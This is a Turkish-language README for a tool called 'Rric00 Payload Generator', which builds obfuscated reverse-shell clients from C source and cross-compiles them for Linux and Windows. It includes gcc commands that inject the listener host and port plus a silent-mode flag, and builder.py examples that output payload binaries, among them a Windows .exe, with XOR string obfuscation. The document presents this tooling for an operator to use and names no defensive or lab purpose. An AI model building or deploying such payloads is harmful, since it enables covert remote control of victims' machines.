# 🛠️ Rric00 Payload Generator (Single-Source Builder)

Rric00 Ters Kabuk (Reverse Shell) için otomatik C kaynak kodu konfigürasyon,
gizleme (obfuscation) ve çapraz derleme (cross-compilation) aracıdır.

---

## 🏛️ Mimari: Tek Kaynak (Single Source of Truth)

Bu generator, C kodlarını ayrı klasörlere kopyalamaz (kod tekrarı / duplication yapmaz).
Doğrudan ana projedeki orijinal C kodlarını (`src/main_client.c`, `src/client/client.c`, `src/common/*.c`)
girdi olarak kullanır.

Operatörün belirlediği `LHOST`, `LPORT`, `SILENT_MODE` gibi değerler, C önişlemcisine
(Preprocessor) `-D` bayrakları aracılığıyla derleme anında doğrudan enjekte edilir:
```bash
gcc -DDEFAULT_HOST="\"192.168.1.50\"" -DDEFAULT_PORT=4444 -DSILENT_MODE ...
```

---

## 📁 Dizin Yapısı

```text
generator/
├── builder.py              # Ana giriş noktası ve CLI arayüzü
├── core/
│   ├── __init__.py         # Paket tanımlayıcısı
│   ├── compiler.py         # gcc ve mingw derleme işlemleri (Single-Source)
│   ├── config_patcher.py   # -D makro bayrakları oluşturucu
│   └── obfuscator.py       # XOR dizgi gizleme ve maskeleme
├── output/
│   └── .gitkeep            # Üretilen payload'ların konumu (gitignore korumalı)
├── requirements.txt        # Python bağımlılıkları (rich, colorama)
└── README.md               # Bu dokümantasyon
```

---

## 🚀 Kurulum

Python 3.8 veya üzeri gereklidir.

```bash
cd generator
pip install -r requirements.txt
```

### Sistem Derleme Araçları

- **Linux Hedef:** `gcc`, `strip`, `make`
- **Windows Hedef (MinGW Cross-Compile):**
  ```bash
  sudo apt install gcc-mingw-w64
  ```

---

## 💡 Kullanım Örnekleri

### 1. Komut Satırı (CLI) Modu

```bash
# Linux için belirtilen IP ve port ile payload üret
python3 builder.py --lhost 192.168.1.50 --lport 4444 --os linux

# Windows için .exe üret
python3 builder.py --lhost 10.0.0.5 --lport 8080 --os windows --output output/payload.exe

# Yardım menüsü
python3 builder.py --help
```

### 2. İnteraktif Menü Modu

```bash
python3 builder.py --interactive
```
